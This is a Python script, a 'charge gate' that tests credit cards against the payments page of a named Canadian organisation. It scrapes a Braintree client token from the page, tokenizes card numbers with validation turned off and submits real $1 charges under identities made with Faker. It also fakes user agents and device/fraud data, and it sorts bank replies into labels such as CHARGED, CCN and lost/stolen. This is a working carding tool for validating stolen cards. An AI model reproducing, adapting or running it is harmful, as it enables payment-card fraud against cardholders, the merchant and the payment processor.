"""
Multi-Merchant Braintree Charge Gate
REAL CHARGE - Submits to actual donation forms to reach the bank
Uses Bell Alliance pattern (known working) with fallback merchants
"""

import requests
import re
import json
import random
from typing import Tuple, Optional
from faker import Faker
from user_agent import generate_user_agent
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Merchant configurations - sites that use Braintree
BRAINTREE_MERCHANTS = [
    {
        "name": "BellAlliance",
        "url": "https://bellalliance.ca/payments/general/",
        "amount": "1.00",
        "currency": "CAD",
    },
]


def _generate_session_id() -> str:
    """Generate a Braintree session ID"""
    chars = '0123456789abcdef'
    return f"{''.join(random.choice(chars) for _ in range(8))}-{''.join(random.choice(chars) for _ in range(4))}-{''.join(random.choice(chars) for _ in range(4))}-{''.join(random.choice(chars) for _ in range(4))}-{''.join(random.choice(chars) for _ in range(12))}"


def _extract_braintree_auth(session: requests.Session, ua: str, url: str) -> Tuple[Optional[str], Optional[dict]]:
    """
    Extract Braintree auth token from page
    Returns (auth_token, form_data)
    """
    headers = {
        'User-Agent': ua,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    }
    
    try:
        response = session.get(url, headers=headers, timeout=30, verify=False)
        if response.status_code != 200:
            return None, None
        
        html = response.text
        
        # Look for Braintree client token (base64 encoded JSON)
        token_patterns = [
            r'["\'](eyJ[A-Za-z0-9+/_=-]{100,})["\']',
            r'client[_-]?token["\'\s:=]+["\']?([A-Za-z0-9+/=]{100,})',
            r'authorization["\'\s:=]+["\']?(production_[a-z0-9_]+)',
        ]
        
        auth_token = None
        for pattern in token_patterns:
            matches = re.findall(pattern, html, re.IGNORECASE)
            for token in matches:
                # Try to decode as base64 JWT-like token
                if token.startswith('eyJ'):
                    try:
                        import base64
                        # JWT has 3 parts, we need the payload
                        parts = token.split('.')
                        if len(parts) >= 2:
                            payload = base64.urlsafe_b64decode(parts[1] + '==')
                            data = json.loads(payload)
                            if 'authorizationFingerprint' in str(data):
                                auth_token = token
                                break
                    except:
                        pass
                elif token.startswith('production_'):
                    auth_token = token
                    break
            if auth_token:
                break
        
        # Extract form data
        form_data = {}
        nonce_match = re.search(r'_wpnonce["\'\s:=]+["\']?([a-f0-9]+)', html)
        if nonce_match:
            form_data['_wpnonce'] = nonce_match.group(1)
        
        state_match = re.search(r'frm_state["\'\s:=]+["\']?([^"\']+)', html)
        if state_match:
            form_data['frm_state'] = state_match.group(1)
        
        action_match = re.search(r'frm_action["\'\s:=]+["\']?([^"\']+)', html)
        if action_match:
            form_data['frm_action'] = action_match.group(1)
        
        form_id_match = re.search(r'form_id["\'\s:=]+["\']?(\d+)', html)
        if form_id_match:
            form_data['form_id'] = form_id_match.group(1)
            
        return auth_token, form_data
        
    except Exception as e:
        return None, None


def _tokenize_card_braintree(session: requests.Session, auth: str, ua: str,
                               card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                               cardholder: str) -> Tuple[Optional[str], Optional[str]]:
    """
    Tokenize card via Braintree GraphQL - NO validate flag so it goes to bank
    Returns (nonce, error_msg)
    """
    url = "https://payments.braintree-api.com/graphql"
    
    full_year = f"20{card_yer}" if len(card_yer) == 2 else card_yer
    session_id = _generate_session_id()
    
    payload = {
        "clientSdkMetadata": {
            "source": "client",
            "integration": "dropin",
            "sessionId": session_id
        },
        "query": "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 cardholderName expirationMonth expirationYear binData { prepaid healthcare debit durbinRegulated commercial payroll issuingBank countryOfIssuance productId } } } }",
        "variables": {
            "input": {
                "creditCard": {
                    "number": card_num,
                    "expirationMonth": card_mon,
                    "expirationYear": full_year,
                    "cvv": card_cvc,
                    "cardholderName": cardholder
                },
                "options": {
                    "validate": False  # Don't validate - let the actual charge validate
                }
            }
        },
        "operationName": "TokenizeCreditCard"
    }
    
    headers = {
        'User-Agent': ua,
        'Content-Type': 'application/json',
        'Accept': '*/*',
        'Authorization': f'Bearer {auth}',
        'Braintree-Version': '2018-05-10',
        'Origin': 'https://assets.braintreegateway.com',
        'Referer': 'https://assets.braintreegateway.com/',
    }
    
    try:
        response = session.post(url, json=payload, headers=headers, timeout=30, verify=False)
        
        if response.status_code == 401:
            return None, "DECLINED - Auth expired"
        
        if response.status_code >= 400:
            return None, f"DECLINED - API error {response.status_code}"
        
        data = response.json()
        
        if 'errors' in data and data['errors']:
            error_msg = data['errors'][0].get('message', 'Unknown error')
            error_lower = error_msg.lower()
            
            if 'cvv' in error_lower or 'cvc' in error_lower or 'security' in error_lower:
                return None, "CCN"
            elif 'expired' in error_lower:
                return None, "DECLINED - Card Expired"
            elif 'invalid' in error_lower and 'number' in error_lower:
                return None, "DECLINED - Invalid Number"
            elif 'luhn' in error_lower:
                return None, "DECLINED - Invalid Luhn"
            
            return None, f"DECLINED - {error_msg[:40]}"
        
        token = data.get('data', {}).get('tokenizeCreditCard', {}).get('token')
        if token:
            return token, None
        
        return None, "DECLINED - No token"
        
    except Exception as e:
        return None, f"DECLINED - {str(e)[:30]}"


def _submit_bellalliance_payment(session: requests.Session, ua: str, 
                                   payment_nonce: str, form_data: dict, 
                                   faker_data: dict, amount: str) -> str:
    """
    Submit payment to Bell Alliance form - THIS REACHES THE BANK
    """
    url = "https://bellalliance.ca/payments/general/"
    
    payload = {
        'item_meta[1]': f"INV-{random.randint(10000, 99999)}",
        'item_meta[2]': amount,
        'item_meta[3]': '',
        'item_meta[4]': 'General Payment',
        'item_meta[5]': faker_data['first_name'],
        'item_meta[6]': faker_data['last_name'],
        'item_meta[7]': faker_data.get('company', ''),
        'item_meta[8]': faker_data['email'],
        'item_meta[9]': faker_data['phone'],
        'item_meta[10]': faker_data['address'],
        'item_meta[11]': '',
        'item_meta[12]': faker_data['city'],
        'item_meta[13]': faker_data['postal'],
        'item_meta[14]': 'Ontario',
        'item_meta[15]': 'Canada',
        'frm_braintree_nonce': payment_nonce,
        'frm_braintree_device_data': json.dumps({
            "device_session_id": _generate_session_id(),
            "fraud_merchant_id": None,
            "correlation_id": _generate_session_id()
        }),
    }
    
    # Add form tokens
    for key, value in form_data.items():
        payload[key] = value
    
    headers = {
        'User-Agent': ua,
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'Origin': 'https://bellalliance.ca',
        'Referer': url,
        'X-Requested-With': 'XMLHttpRequest',
    }
    
    try:
        response = session.post(url, data=payload, headers=headers, timeout=45, verify=False)
        text = response.text.lower()
        
        # Check for success indicators
        if 'thank' in text or 'success' in text or 'approved' in text:
            return f"CHARGED ${amount} ✅ [BellAlliance/Braintree]"
        
        # Check for specific decline reasons from bank
        if 'insufficient' in text or 'funds' in text:
            return "DECLINED - Insufficient Funds"
        if 'cvv' in text or 'cvc' in text or 'security code' in text:
            return "CCN"
        if 'expired' in text:
            return "DECLINED - Card Expired"
        if 'do not honor' in text or 'do_not_honor' in text:
            return "DECLINED - Do Not Honor"
        if 'lost' in text or 'stolen' in text:
            return "DECLINED - Lost/Stolen Card"
        if 'fraud' in text:
            return "DECLINED - Fraud"
        if 'decline' in text:
            return "DECLINED - Bank Declined"
        if 'invalid' in text:
            return "DECLINED - Invalid Card"
        if 'error' in text:
            return "DECLINED - Processing Error"
        
        return "DECLINED - Unknown Response"
        
    except Exception as e:
        return f"DECLINED - {str(e)[:30]}"


def check(card_num: str, card_mon: str, card_yer: str, card_cvc: str, amount: str = "dollar") -> str:
    """
    Real charge check via Braintree merchant
    Amount parameter is ignored - uses merchant minimum
    """
    session = requests.Session()
    ua = generate_user_agent()
    fake = Faker('en_CA')  # Canadian faker for Bell Alliance
    
    # Generate fake data
    faker_data = {
        'first_name': fake.first_name(),
        'last_name': fake.last_name(),
        'email': fake.email(),
        'phone': fake.phone_number()[:12],
        'address': fake.street_address(),
        'city': fake.city(),
        'postal': fake.postcode(),
        'company': '',
    }
    cardholder = f"{faker_data['first_name']} {faker_data['last_name']}"
    
    # Try Bell Alliance (known working)
    merchant = BRAINTREE_MERCHANTS[0]
    
    # Extract auth token from page
    auth_token, form_data = _extract_braintree_auth(session, ua, merchant['url'])
    
    if not auth_token:
        return "DECLINED - Could not extract auth token"
    
    # Tokenize card
    nonce, token_error = _tokenize_card_braintree(session, auth_token, ua, 
                                                   card_num, card_mon, card_yer, card_cvc, 
                                                   cardholder)
    
    if not nonce:
        return token_error
    
    # Submit to merchant form - THIS REACHES THE BANK
    result = _submit_bellalliance_payment(session, ua, nonce, form_data or {}, 
                                           faker_data, merchant['amount'])
    
    return result


def check_cent(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    return check(card_num, card_mon, card_yer, card_cvc, "cent")


def check_fifty(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    return check(card_num, card_mon, card_yer, card_cvc, "fifty")


def check_dollar(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    return check(card_num, card_mon, card_yer, card_cvc, "dollar")


if __name__ == "__main__":
    import sys
    if len(sys.argv) >= 5:
        result = check(sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4])
        print(result)
    else:
        print("Usage: python bt_multi_charge.py <card_num> <month> <year> <cvv>")
